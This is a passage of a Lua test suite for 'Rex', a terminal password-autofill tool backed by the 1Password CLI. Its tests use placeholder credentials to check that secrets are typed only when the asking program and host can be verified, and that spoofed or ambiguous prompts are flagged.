              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row,
              write_fails = true }
  local out = M.run(ctx, world(w))
  check("R32 not reported as typed", out.typed, false)
  check("R32 says so", w.picks[2].items[1].title, "Rex could not type into the terminal")
  check("R32 not remembered", read_file(STATE), "")
  check("R32 the op session is ended", table.concat(w.execs, "\n"):find("signout", 1, true) ~= nil, true)
  w.write_fails = nil
  out = M.run(ctx, world(w))
  check("R32b the next request is not taken for a repeat", w.picks[1].title, "Type password for ssh deploy@prod-db.example.com")
  check("R32b and types", w.writes[1], "S3cr3t-prod-db!\r")
end

-- R33. closing a question, or letting it time out, counts as no
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 665 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  M.run(ctx, world(w))
  w.choose = closed
  local out = M.run(ctx, world(w))
  check("R33 'already typed here' closed: asked", w.picks[1].title, "Already typed here, and nothing was printed since")
  check("R33 'already typed here' closed: nothing typed", out.typed, false)
  check("R33 'already typed here' closed: 1Password was not asked", op_calls(w), 0)
  w.choose = go_then(first_row)
  out = M.run(ctx, world(w))
  check("R33b a deliberate yes types again", w.writes[1], "S3cr3t-prod-db!\r")

  reset()
  w = { mode = RAW, fg = { name = "ssh", pid = 666 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db:~$ ", op = fake_op(ITEMS_JSON), choose = function() return nil, "timeout" end }
  out = M.run(ctx, world(w))
  check("R33c 'can't confirm' timed out: nothing typed", out.typed, false)
  check("R33c 'can't confirm' timed out: 1Password was not asked", op_calls(w), 0)

  reset()
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 667 }, ps = "ssh shared-dev.example.net",
        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = closed }
  out = M.run(ctx, world(w))
  check("R33d 'check this prompt' closed: asked", w.picks[1].title, "Check this prompt before filling")
  check("R33d 'check this prompt' closed: nothing typed", out.typed, false)
  check("R33d 'check this prompt' closed: 1Password was not asked", op_calls(w), 0)
end

-- R34. started from the command palette; remember = false; the options reach op
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 670 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run({ block_id = "block:test", origin = "palette" }, world(w))
  check("R34 from the palette: typed", out.typed, true)
  local ok = pcall(M.run, { block_id = "block:test" }, world(w))
  check("R34 a start that reports no origin is refused", ok, false)

  reset({ remember = false })
  w.fg = { name = "ssh", pid = 671 }
  out = M.run(ctx, world(w))
  check("R34b remember off: typed", out.typed, true)
  check("R34b remember off: nothing is saved", read_file(STATE), "")
  w.fg = { name = "ssh", pid = 672 }
  M.run(ctx, world(w))
  check("R34b remember off: next time it is a match, not a memory", w.picks[1].items[1].detail, "match")

  local op_env = { OP_BIOMETRIC_UNLOCK_ENABLED = "true" }
  reset({ vault = "Work", tag = "terminal", account = "my.1password.com", categories = "Login,Server", op_env = op_env })
  w.fg = { name = "ssh", pid = 673 }
  out = M.run(ctx, world(w))
  local list_line, read_line, out_line
  for _, line in ipairs(w.execs) do
    if line:find(" item list ", 1, true) then list_line = line end
    if line:find(" read ", 1, true) then read_line = line end
    if line:find(" signout", 1, true) then out_line = line end
  end
  check("R34c the list is asked for with the options", list_line, root ..
    "/test/fake-op item list --format json --categories Login,Server --tags terminal --vault Work --account my.1password.com")
  check("R34c the read names the account", read_line and read_line:find("--account my.1password.com", 1, true) ~= nil, true)
  check("R34c the sign-out names the account", out_line and out_line:find("--account my.1password.com", 1, true) ~= nil, true)
  check("R34c op gets the extra environment", w.op_opts and w.op_opts.env, op_env)
  check("R34c op gets an empty standard input", w.op_opts and w.op_opts.stdin, "")
end

-- R35. an item whose secret is not called "password"; op is not installed
do
  reset()
  local real = fake_op(ITEMS_JSON)
  local w = { mode = HIDDEN, fg = { name = "python3", pid = 675 }, text = "Token: \nPassword: ", choose = titled("Deploy token") }
  w.op = function(argv)
    local a = table.concat(argv, " ")
    if a:find("item get api1aaaaaaaaaaaaaaaaaaaaaa --format json --reveal", 1, true) then
      return ran('{"fields":[{"id":"notesPlain","type":"STRING","purpose":"NOTES"},{"id":"credential","type":"CONCEALED","value":"tok-live-123"}]}')
    end
    return real(argv)
  end
  local out = M.run(ctx, world(w))
  check("R35 the item's concealed field is typed", w.writes[1], "tok-live-123\r")
  local reveals = 0
  for _, line in ipairs(w.execs) do
    if line:find("--reveal", 1, true) then reveals = reveals + 1 end
  end
  check("R35 one item was revealed, after it was picked", reveals, 1)
  check("R35 the secret is on no command line", table.concat(w.execs, "\n"):find("tok-live", 1, true), nil)

  reset({ op = "/nonexistent/place/op" })
  w = { mode = HIDDEN, fg = { name = "python3", pid = 676 }, text = "Password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R35b op not installed: says so", w.picks[1].items[1].title, "The 1Password CLI (op) was not found")
  check("R35b op not installed: says what to do", w.picks[1].items[1].subtitle, "Install it, or set the op option to its path.")
  check("R35b op not installed: nothing typed", out.typed, false)
end

-- Who gets what is typed ---------------------------------------------------------------------
-- The look at every process of the job: who has the terminal open, whose input it is, and which
-- processes can't be looked into.
do
  local function context_of(w, c)
    local env = world(w)
    local snap = M.snapshot(env, "b")
    return M.context(env, snap, c or {}), snap
  end
  local function count_execs(w, what)
    local n = 0
    for _, line in ipairs(w.execs) do
      if line:find(what, 1, true) then n = n + 1 end
    end
    return n
  end

  -- ssh leads a pipeline and the program at its other end asks. psql has the terminal open, and
  -- the ssh still has it as its input: either of them can get the line.
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 700 }, ps = "ssh deploy@prod-db.example.com pg_dump app",
              job = { { pid = 701, ppid = 90, args = "psql -h db1.staging.internal -U app_rw app", stdin = "->0x1" } },
              reading = 2, text = "Password for user app_rw: " }
  local c = context_of(w)
  check("pipeline, another program asks: doubt", c.doubt, "Rex can't tell which program is asking: psql or ssh")
  check("pipeline, another program asks: no conflict", c.conflict, nil)
  check("pipeline, another program asks: nothing is vouched for", c.vouched, nil)
  check("pipeline, another program asks: not taken for ssh's question", c.service, nil)
  check("pipeline, another program asks: its own host only orders the list", c.host, "db1.staging.internal")
  check("pipeline, another program asks: who can get the answer", c.standing, "701||700|")
  -- with ssh -n the ssh can't take the line, although the terminal stays its input: psql asks
  -- for itself
  w.ps = "ssh -n deploy@prod-db.example.com pg_dump app"
  c = context_of(w)
  check("pipeline, ssh without input: who can get the answer", c.standing, "701|||")
  check("pipeline, ssh without input: no doubt", c.doubt, nil)
  check("pipeline, ssh without input: the program that asks", c.program, "psql")
  check("pipeline, ssh without input: its service", c.service, "postgres")
  check("pipeline, ssh without input: its host", c.host, "db1.staging.internal")
  check("pipeline, ssh without input: vouched", c.vouched, true)
  check("pipeline, ssh without input: the ssh host is not mixed in", c.dest, nil)
  -- the same when its input is not the terminal at all
  w.stdin = { [1] = "/dev/null" }
  c = context_of(w)
  check("pipeline, ssh reads from nowhere: no doubt", c.doubt, nil)
  check("pipeline, ssh reads from nowhere: the program that asks", c.program, "psql")
  w.stdin = nil
  -- -f and letters in a cluster or after the host count too; an -n of the far command, the value
  -- of another option, a command line that can't be read and the -W ssh do not
  local either = "Rex can't tell which program is asking: psql or ssh"
  for _, t in ipairs({
    { "ssh -f deploy@prod-db.example.com pg_dump app", nil },
    { "ssh -Tn deploy@prod-db.example.com pg_dump app", nil },
    { "ssh deploy@prod-db.example.com -n pg_dump app", nil },
    { "ssh deploy@prod-db.example.com cat -n /etc/motd", either },
    { "ssh -l n deploy@prod-db.example.com pg_dump app", either },
    { "ssh -N deploy@prod-db.example.com", either },
    { "ssh -o ProxyCommand=nc -n %h %p deploy@prod-db.example.com", either },
    { "ssh -n -W [db.internal]:22 deploy@prod-db.example.com", either, { [1] = "/dev/ttys003" } },
  }) do
    w.ps, w.stdin = t[1], t[3]
    check("pipeline [" .. t[1] .. "]: doubt", context_of(w).doubt, t[2])
  end
  w.stdin = nil
  -- an ssh -n that asks for itself holds the terminal like any other
  w.ps, w.reading, w.text = "ssh -n deploy@prod-db.example.com pg_dump app", 1, "deploy@prod-db.example.com's password: "
  c = context_of(w)
  check("ssh -n asks for itself: no doubt", c.doubt, nil)
  check("ssh -n asks for itself: vouched", c.vouched, true)
  check("ssh -n asks for itself: its host", c.host, "prod-db.example.com")
  check("ssh -n asks for itself: who can get the answer", c.standing, "700|||")
  w.ps, w.reading = "ssh -n deploy@prod-db.example.com pg_dump app", 2
  -- a prompt that names a host there was checked by nothing: a server can print through the ssh
  w.text = "deploy@prod-db.example.com's password: "
  w.job = { { pid = 701, ppid = 90, args = "python3 tool.py", stdin = "->0x1" } }
  c = context_of(w)
  check("pipeline, the other program shows a host: doubt", c.doubt, "Check which program is asking before choosing an item")
  check("pipeline, the other program shows a host: not vouched", c.vouched, nil)

  w.job = { { pid = 701, ppid = 90, args = "git fetch", stdin = "->0x1" } }
  w.text = "Password for 'https://octo@github.com': "
  check("git prompt next to an ssh cannot vouch for a host", context_of(w).doubt, "Rex can't check the host this prompt names")

  -- ssh's own helper asks (an askpass program in the terminal, a sign-in helper from the ssh
  -- settings): the ssh in front only waits for it
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 710 }, ps = "ssh deploy@prod-db.example.com",
        job = { "sh /Users/me/bin/askpass.sh" }, reading = 2, text = "Password: " }
  c = context_of(w)
  check("helper of ssh asks: the ssh only waits", c.standing, "711||710|")
  check("helper of ssh asks: not ssh's question", c.vouched, nil)
  check("helper of ssh asks: no host is guessed", c.host, nil)
  check("helper of ssh asks: the program that asks", c.program, "sh")
  check("helper of ssh asks: no doubt for a prompt that names nobody", c.doubt, nil)
  w.text = "deploy@prod-db.example.com's password: "
  check("helper of ssh asks and shows a host: doubt", context_of(w).doubt, "Check which program is asking before choosing an item")

  -- a script: an ssh that only carries a tunnel in the background, and a program that asks
  w = { mode = HIDDEN, fg = { name = "bash", pid = 720 }, ps = "bash ./report.sh",
        job = { { pid = 721, args = "ssh -N -L 5432:localhost:5432 deploy@prod-db.example.com", stdin = "/dev/null" },
                { pid = 722, args = "psql -h localhost -U app_rw app" } },
        reading = 3, text = "Password for user app_rw: " }
  c = context_of(w)
  check("tunnel in the background, psql asks: no doubt", c.doubt, nil)
  check("tunnel in the background, psql asks: its service", c.service, "postgres")
  check("tunnel in the background, psql asks: its host", c.host, "localhost")
  check("tunnel in the background, psql asks: the tunnel's host is not mixed in", c.dest, nil)
  -- the same tunnel started with the terminal as its input can take the line
  w.job[1].stdin = nil
  c = context_of(w)
  check("tunnel with the terminal as input, psql asks: doubt", c.doubt, "Rex can't tell which program is asking: psql or ssh")
  check("tunnel with the terminal as input, psql asks: not vouched", c.vouched, nil)

  -- a program that asks on its plain input (nobody has /dev/tty open), next to an idle ssh
  w = { mode = HIDDEN, fg = { name = "bash", pid = 730 }, ps = "bash ./login.sh",
        job = { { pid = 731, args = "ssh -N -L 8200:localhost:8200 deploy@prod-db.example.com", stdin = "/dev/null" },
                { pid = 732, args = "vault login -method=userpass username=me" } },
        reading = false, text = "Password (will be hidden): " }
  c = context_of(w)
  check("plain input, idle ssh: the program that asks", c.program, "vault")
  check("plain input, idle ssh: no doubt", c.doubt, nil)
  check("plain input, idle ssh: no host", c.host, nil)
  check("plain input, idle ssh: who can get the answer", c.standing, "|||732")
  w.job[1].stdin = nil
  c = context_of(w)
  check("plain input, an ssh that reads too: doubt", c.doubt, "Rex can't tell which program is asking: ssh or vault")

  -- stty -echo; ssh host sudo -S ...: nobody has /dev/tty open, the line goes through the ssh
  w = { mode = HIDDEN, fg = { name = "bash", pid = 740 }, ps = "bash ./restart.sh",
        job = { "ssh deploy@prod-db.example.com sudo -S systemctl restart big" }, reading = false,
        text = "[sudo] password for deploy: " }
  c = context_of(w)
  check("echo turned off around ssh: its host", c.host, "prod-db.example.com")
  check("echo turned off around ssh: vouched", c.vouched, true)
  check("echo turned off around ssh: the far side's sudo", c.service, "sudo")
  check("echo turned off around ssh: no conflict", c.conflict, nil)
  check("echo turned off around ssh: no doubt", c.doubt, nil)

  -- a script whose own read -s asks while its ssh runs without input: no ssh gets that
  w = { mode = HIDDEN, fg = { name = "bash", pid = 745 }, ps = "bash ./ask.sh",
        job = { { pid = 746, args = "ssh deploy@prod-db.example.com tail -f log", stdin = "/dev/null" } },
        reading = false, text = "Password: " }
  c = context_of(w)
  check("the script reads, its ssh has no input: no host", c.host, nil)
  check("the script reads, its ssh has no input: no doubt", c.doubt, nil)
  check("the script reads, its ssh has no input: the program", c.program, "bash")
  -- with ssh in front and nobody able to take the line, Rex can't tell
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 747 }, ps = "ssh deploy@prod-db.example.com", stdin = { [1] = "/dev/null" },
        reading = false, text = "Password: " }
  c = context_of(w)
  check("ssh in front, nobody can take the line: doubt", c.doubt, "Rex can't tell which program is asking")
  check("ssh in front, nobody can take the line: no host", c.host, nil)

  -- processes of root can't be looked into. sudo only waits for what it started; anything else
  -- that can't be seen may be the one asking.
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 750 }, pgid = 748, leader = "sudo ssh deploy@prod-db.example.com",
        ps = "ssh deploy@prod-db.example.com", unseen = true, text = "Password: " }
  c = context_of(w)
  check("sudo ssh, bare prompt: the ssh's host", c.host, "prod-db.example.com")
  check("sudo ssh, bare prompt: vouched", c.vouched, true)
  -- no look possible at all (lsof can't run): a job of nothing but ssh and the sudo that started it
  w.lsof = false
  c = context_of(w)
  check("sudo ssh, no look possible, bare prompt: still the ssh's host", c.host, "prod-db.example.com")
  check("sudo ssh, no look possible: nothing is known about the terminal", c.standing, "?")
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 751 }, ps = "ssh deploy@prod-db.example.com pg_dump app",
        job = { { pid = 754, ppid = 90, args = "mysql -u root -p" } }, lsof = false, text = "Enter password: " }
  c = context_of(w)
  check("no look possible, another program in the job, bare prompt: nothing is guessed", c.host, nil)
  check("no look possible, another program in the job, bare prompt: doubt", c.doubt, "Rex can't tell which program is asking")
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 752 }, ps = "ssh deploy@prod-db.example.com pg_dump app",
        job = { { pid = 753, ppid = 90, args = "mysql -u root -p", unseen = true } }, reading = false, text = "Enter password: " }
  c = context_of(w)
  check("a program that can't be looked into may be asking: doubt", c.doubt, "Rex can't tell which program is asking: mysql or ssh")
  check("a program that can't be looked into may be asking: not vouched", c.vouched, nil)

  -- under make, "sudo ssh" is the only one that can get the answer, but nothing was seen of it:
  -- a prompt that names its host is its own, one that names nobody is not taken for its question
  w = { mode = HIDDEN, fg = { name = "make", pid = 1200 }, ps = "make deploy",
        job = { { pid = 1201, args = "sudo ssh deploy@prod-db.example.com uptime", unseen = true },
                { pid = 1202, ppid = 1201, args = "ssh deploy@prod-db.example.com uptime", unseen = true } },
        text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("sudo ssh under make: who can get the answer", c.standing, "|1202||")
  check("sudo ssh under make, the prompt names its host: host", c.host, "prod-db.example.com")
  check("sudo ssh under make, the prompt names its host: vouched", c.vouched, true)
  w.text = "Password: "
  c = context_of(w)
  check("sudo ssh under make, bare prompt: nothing is guessed", c.host, nil)
  check("sudo ssh under make, bare prompt: doubt", c.doubt, "Rex can't tell which program is asking")

  -- a process that has ended and waits to be collected is no part of the job
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 755 }, ps = "ssh deploy@prod-db.example.com",
        job = { { pid = 756, args = "<defunct>", stat = "Z+", unseen = true } }, text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("a zombie in the job: left out", c.job_key, "755")
  check("a zombie in the job: no doubt", c.doubt, nil)
  check("a zombie in the job: vouched", c.vouched, true)

  -- ps shows "(ssh)" for a process whose command line it can't read: still an ssh, going nowhere known
  w = { mode = HIDDEN, fg = { name = "bash", pid = 757 }, ps = "bash ./deploy.sh", job = { "(ssh)" }, text = "Password: " }
  c = context_of(w)
  check("an ssh ps can't read: doubt", c.doubt, "Rex can't tell where this ssh goes")
  check("an ssh ps can't read: no host", c.host, nil)
  w.text = "deploy@prod-db.example.com's password: "
  check("an ssh ps can't read, the prompt names a host: flagged", context_of(w).conflict,
    "Rex can't tell where this ssh goes, but the prompt names prod-db.example.com")
  w = { mode = HIDDEN, fg = { name = "make", pid = 758 }, ps = "make deploy", job = { "-zsh -c ./x.sh" }, text = "Password: " }
  check("a login shell's dash is not part of its name", context_of(w).job_key, "758,759")

  -- no ssh in the job: under make, the database client that alone has the terminal is the one asking
  w = { mode = HIDDEN, fg = { name = "make", pid = 760 }, ps = "make migrate",
        job = { { pid = 761, args = "sh -c psql -h db1.staging.internal -U app_rw app" },
                { pid = 762, ppid = 761, args = "psql -h db1.staging.internal -U app_rw app" } },
        reading = 3, text = "Password for user app_rw: " }
  c = context_of(w)
  check("psql under make: the program that asks", c.program, "psql")
  check("psql under make: service", c.service, "postgres")
  check("psql under make: host", c.host, "db1.staging.internal")
  check("psql under make: vouched", c.vouched, true)
  w.unseen = { 2 }
  c = context_of(w)
  check("psql under make, a process that can't be looked into: the program in front stays", c.program, "make")

  -- more ssh than are read up front
  local many = {}
  for i = 1, 8 do many[i] = "ssh web" .. i .. ".example.com uptime" end
  w = { mode = HIDDEN, fg = { name = "bash", pid = 770 }, ps = "bash ./all.sh", job = many, reading = false, text = "Password: " }
  c = context_of(w)
  check("eight ssh that can all take the line: doubt", c.doubt, "Rex can't tell which host is asking")
  check("eight ssh: at most six names are looked up", count_execs(w, "/usr/bin/ssh -G"), 6)
  w.text = "me@web8.example.com's password: "
  c = context_of(w)
  check("eight ssh, the prompt names one that was not read: no false statement", c.conflict, nil)
  check("eight ssh, the prompt names one that was not read: doubt", c.doubt, "Rex can't tell which host is asking")
  many = {}
  for i = 1, 20 do many[i] = "ssh deploy@prod-db.example.com uptime" end
  w = { mode = HIDDEN, fg = { name = "bash", pid = 800 }, ps = "bash ./all.sh", job = many, reading = false,
        text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("twenty ssh to one host: one lookup", count_execs(w, "/usr/bin/ssh -G"), 1)
  check("twenty ssh to one host: no doubt", c.doubt, nil)
  check("twenty ssh to one host: host", c.host, "prod-db.example.com")
  check("twenty ssh to one host: vouched", c.vouched, true)
  w.text = "Password: "
  c = context_of(w)
  check("twenty ssh to one host under a script, bare prompt: nothing is guessed", c.host, nil)
  check("twenty ssh to one host under a script, bare prompt: doubt", c.doubt, "Rex can't tell which program is asking")

  -- a job too big to look at: nothing is known about who has the terminal
  many = { "ssh deploy@prod-db.example.com uptime" }
  for i = 2, 60 do many[i] = "sleep 300" end
  w = { mode = HIDDEN, fg = { name = "bash", pid = 830 }, ps = "bash ./big.sh", job = many, text = "Password: " }
  c = context_of(w)
  check("sixty processes: lsof is not asked", count_execs(w, "/usr/sbin/lsof"), 0)
  check("sixty processes: nothing is known", c.standing, "?")
  check("sixty processes, bare prompt: nothing is guessed", c.host, nil)
  check("sixty processes, bare prompt: doubt", c.doubt, "Rex can't tell which program is asking")
  w.text = "deploy@prod-db.example.com's password: "
  c = context_of(w)
  check("sixty processes, the prompt names the only ssh's host: its host", c.host, "prod-db.example.com")
  check("sixty processes, the prompt names the only ssh's host: no doubt", c.doubt, nil)

  -- command lines of a megabyte, and a program name of 35,000 bytes
  local started = os.clock()
  w = { mode = HIDDEN, fg = { name = "bash", pid = 900 }, ps = "bash ./clean.sh",
        job = { "rm " .. string.rep("some-file-name.txt ", 55000), "ssh deploy@prod-db.example.com uptime" },
        reading = 3, text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("a command line of a megabyte: read", c.host, "prod-db.example.com")
  check("a command line of a megabyte: job", c.job_key, "900,901,902")
  -- rm has the terminal as its input too, but the ssh holds it: a program next to the one that
  -- holds the terminal is not taken to be reading
  check("a program next to the ssh that holds the terminal: no doubt", c.doubt, nil)
  check("a program next to the ssh that holds the terminal: vouched", c.vouched, true)
  w = { mode = HIDDEN, fg = { name = "bash", pid = 905 }, ps = "bash ./odd.sh",
        job = { string.rep("x", 35000) .. " arg", "ssh deploy@prod-db.example.com uptime" },
        reading = 3, text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("a program name of 35,000 bytes: read", c.host, "prod-db.example.com")
  check("long command lines take no time to read", os.clock() - started < 3, true)

  -- mosh starts its ssh with a helper of its own as the ProxyCommand (the line the real launcher builds)
  local mosh_ssh = "ssh -n -tt -S none -o ProxyCommand='/opt/homebrew/bin/mosh' '--family=prefer-inet' --fake-proxy -- %h %p"
    .. " alice@web1.example.com -- mosh-server 'new' '-c' '256' '-s' '-l' 'LANG=en_US.UTF-8'"
  local a = M.parse_command("ssh", mosh_ssh)
  check("mosh's ssh: host", a.host, "web1.example.com")
  check("mosh's ssh: user", a.user, "alice")
  a = M.parse_command("ssh", "ssh -n -tt -S none -oProxyCommand=/usr/bin/mosh --family=inet --fake-proxy -- %h %p -p 2222 web1 -- mosh-server new")
  check("mosh's ssh, joined option and a port: host", a.host, "web1")
  a = M.parse_command("ssh", "ssh -o ProxyCommand='/Users/me/My Tools/mosh' '--family=prefer-inet' --fake-proxy -- %h %p alice@web1.example.com")
  check("mosh's ssh, a path with a space: host", a.host, "web1.example.com")
  a = M.parse_command("ssh", "ssh -o ProxyCommand=nc --fake-proxy %h %p alice@web1.example.com")
  check("another ProxyCommand is still not read", a.host, nil)
  w = { mode = HIDDEN, fg = { name = "perl", pid = 910 }, ps = "perl /opt/homebrew/bin/mosh alice@web1.example.com",
        job = { mosh_ssh }, text = "alice@web1.example.com's password: " }
  c = context_of(w)
  check("mosh login: no conflict", c.conflict, nil)
  check("mosh login: no doubt", c.doubt, nil)
  check("mosh login: host", c.host, "web1.example.com")
  check("mosh login: user", c.user, "alice")
  check("mosh login: service", c.service, "ssh")
  w.text = "alice@bank.example.org's password: "
  check("mosh login, the prompt names another host: flagged", context_of(w).conflict,
    "The ssh that perl started goes to web1.example.com, but the prompt names bank.example.org")
  w.text = "(alice@web1.example.com) Duo two-factor login for alice\nPasscode or option (1-1): "
  c = context_of(w)
  check("mosh login, a code prompt whose last line names nobody: service", c.service, "ssh")
  check("mosh login, a code prompt: title", M.title("otp", c, false), "Type one-time code for ssh alice@web1.example.com")

  -- su: without the name of the user it switches to, any item of the machine would pass
  c = context_of({ mode = HIDDEN, fg = { name = "su", pid = 920 }, ps = "su -c whoami", text = "Password:" })
  check("su -c: doubt", c.doubt, "Rex can't see which user su is switching to")
  c = context_of({ mode = HIDDEN, fg = { name = "su", pid = 921 }, ps = "su", text = "Password:" })
  check("su alone: root, no doubt", tostring(c.user) .. "/" .. tostring(c.doubt), "root/nil")
  w = { mode = HIDDEN, fg = { name = "su", pid = 922 }, ps = "su - postgres", text = "Password:" }
  c = context_of(w, { server = "devbox" })
  check("su on another Rex server: doubt names the server", c.doubt, "Rex can't see which user su is switching to on devbox")
  check("su on another Rex server: host", c.host, "devbox")
  check("su on another Rex server: no commands are run", #w.execs, 0)

  -- A shell on a terminal of its own (script, sudo -s). Rex keeps naming that shell; ps says which
  -- job is in front on the inner terminal.
  w = { mode = RAW, fg = { name = "zsh", pid = 930 }, ps = "/bin/zsh -f", tpgid = 940,
        inner = { { pid = 940, ppid = 930, args = "python3 /x/prompt.py hidden plain" } }, text = "Password: " }
  local snap
  c, snap = context_of(w)
  check("inner terminal: the pane itself is raw", snap.tier, "raw")
  check("inner terminal: the program in front there", c.program, "python3")
  check("inner terminal: not a lone shell", c.shell_alone, nil)
  check("inner terminal: the job is the inner one", c.job_key, "940")
  check("inner terminal: its job is listed by the group in front there", w.execs[2], "/bin/ps -o pid=,ppid=,stat=,args= -g 940")
  check("inner terminal: known by its leader", c.standing, "-940")
  check("inner terminal: title", M.title("password", c, true), "Can't verify this prompt. Type password inside python3")
  w.inner = { { pid = 940, ppid = 930, args = "sudo -k true" } }
  c = context_of(w)
  check("inner terminal, sudo: service", c.service, "sudo")
  check("inner terminal, sudo: host", c.host, "this-mac")
  w.inner = { { pid = 940, ppid = 930, args = "ssh deploy@prod-db.example.com" } }
  w.text = "deploy@prod-db.example.com's password: "
  c = context_of(w)
  check("inner terminal, ssh: host", c.host, "prod-db.example.com")
  check("inner terminal, ssh: vouched", c.vouched, true)
  w.text = "deploy@db7.internal's password: "
  check("inner terminal, ssh, the prompt names another host: flagged", context_of(w).conflict,
    "This ssh goes to prod-db.example.com, but the prompt names db7.internal")
  -- the shell itself in front on its terminal: a shell prompt
  w = { mode = RAW, fg = { name = "zsh", pid = 930 }, ps = "/bin/zsh -f", text = "% " }
  c = context_of(w)
  check("inner terminal, the shell at its own prompt: a lone shell", c.shell_alone, true)

  -- M.standing gives the same text again as long as nothing changed
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 950 }, ps = "ssh -J ops@jump.example.com deploy@target.internal",
        job = { "/usr/bin/ssh -l ops -W [target.internal]:22 jump.example.com" }, reading = 2,
        text = "ops@jump.example.com's password: " }
  local env = world(w)
  snap = M.snapshot(env, "b")
  c = M.context(env, snap, {})
  check("standing: the same on a second look", M.standing(env, snap, {}), c.standing)
  w.reading = { 1, 2 }
  check("standing: differs once another process has the terminal too", M.standing(env, snap, {}) ~= c.standing, true)
  check("standing: nothing for a pane of another Rex server", M.standing(env, snap, { server = "devbox" }), nil)
end

-- Command lines of database tools ------------------------------------------------------------
do
  local function parsed(name, line)
    local a = M.parse_command(name, line)
    return tostring(a.user) .. "@" .. tostring(a.host)
  end
  check("mongosh --host host:port", parsed("mongosh", "mongosh --host db4.example.com:27017 -u admin"), "admin@db4.example.com")
  check("mongosh --host with a replica set", parsed("mongosh", "mongosh --host rs0/db4.example.com:27017,db5.example.com:27017"),
    "nil@db4.example.com")
  check("mongosh host:port/db", parsed("mongosh", "mongosh db4.example.com:27017/admin -u admin"), "admin@db4.example.com")
  check("mongosh host/db", parsed("mongosh", "mongosh db4.example.com/admin"), "nil@db4.example.com")
  check("mongosh host:port", parsed("mongosh", "mongosh db4:27017"), "nil@db4")
  check("mongosh with only a database name", parsed("mongosh", "mongosh admin"), "nil@nil")
  check("mongosh with a script", parsed("mongosh", "mongosh ./seed/data.js"), "nil@nil")
  check("mongodump --uri=", parsed("mongodump", "mongodump --uri=mongodb://backup@db4.example.com:27017/app"), "backup@db4.example.com")
  check("mysql -U is a switch", parsed("mysql", "mysql -U -h db.corp.example -u root -p"), "root@db.corp.example")
  check("mysqldump", parsed("mysqldump", "mysqldump -h db.corp.example -u backup -p shop"), "backup@db.corp.example")
  check("mysqladmin", parsed("mysqladmin", "mysqladmin --host=db.corp.example --user=root -p status"), "root@db.corp.example")
  check("mariadb-dump", parsed("mariadb-dump", "mariadb-dump -hdb.corp.example -ubackup -p shop"), "backup@db.corp.example")
  check("pg_restore", parsed("pg_restore", "pg_restore -h db1.staging.internal -U app_rw -d app dump.tar"), "app_rw@db1.staging.internal")
  check("pg_dump", parsed("pg_dump", "pg_dump --host db1.staging.internal --username app_rw app"), "app_rw@db1.staging.internal")
  check("pgcli -u", parsed("pgcli", "pgcli -h db1.staging.internal -u app_rw app"), "app_rw@db1.staging.internal")
  check("pgcli -U", parsed("pgcli", "pgcli -h db1.staging.internal -U app_rw app"), "app_rw@db1.staging.internal")
  check("psql -u is not its user option", parsed("psql", "psql -h db1.staging.internal -u app"), "nil@db1.staging.internal")
  check("psql with a socket folder", parsed("psql", "psql -h /var/run/postgresql -U app"), "app@nil")
  check("redis-cli -u with a URI", parsed("redis-cli", "redis-cli -u redis://cache@cache1.internal:6379/0"), "cache@cache1.internal")
  check("redis-cli -h", parsed("redis-cli", "redis-cli -h cache1.internal -p 6379 --user cache --askpass"), "cache@cache1.internal")
  local w = { mode = HIDDEN, fg = { name = "mysqldump", pid = 960 }, ps = "mysqldump -h db.corp.example -u backup -p shop",
              text = "Enter password: " }
  local env = world(w)
  local c = M.context(env, M.snapshot(env, "b"), {})
  check("mysqldump is read like mysql: service", c.service, "mysql")
  check("mysqldump is read like mysql: host", c.host, "db.corp.example")
  check("mysqldump is read like mysql: title", M.title("password", c, false), "Type password for mysql backup@db.corp.example")
end

-- Scoring: nicknames, addresses and API keys --------------------------------------------------
do
  local function match_of(item, c)
    local _, match, other = M.score(item, c)
    return match, other
  end
  -- "ssh prod" resolved to 10.0.0.5: an item titled "prod" whose own address is another machine
  local c = { host = "10.0.0.5", alias = "prod", user = "deploy", service = "ssh" }
  check("nickname in the title, another address saved: no match",
    (match_of({ id = "a", title = "prod", category = "SERVER", additional_information = "deploy", urls = { { href = "ssh://10.9.9.9" } } }, c)), false)
  check("nickname in the title, this address saved: match",
    (match_of({ id = "a", title = "prod", category = "SERVER", additional_information = "deploy", urls = { { href = "ssh://10.0.0.5" } } }, c)), true)
  check("nickname in the title, no address saved: manual choice",
    (match_of({ id = "a", title = "prod", category = "SERVER", additional_information = "deploy" }, c)), false)
  check("the address in the title cannot override a different saved address",
    (match_of({ id = "a", title = "box 10.0.0.5", category = "SERVER", additional_information = "deploy", urls = { { href = "ssh://10.9.9.9" } } }, c)), false)
  -- an API key is not the login of a machine
  check("an API key titled with the nickname: no match",
    (match_of({ id = "a", title = "Stripe prod API key", category = "API_CREDENTIAL" }, c)), false)
  c = { host = "prod-db.example.com", user = "deploy", service = "ssh" }
  check("an API key titled with a short name: no match",
    (match_of({ id = "a", title = "prod-db token", category = "API_CREDENTIAL" }, { host = "prod-db", user = "deploy", service = "ssh" })), false)
  check("an API key titled with the full host name: match",
    (match_of({ id = "a", title = "prod-db.example.com token", category = "API_CREDENTIAL" }, c)), true)
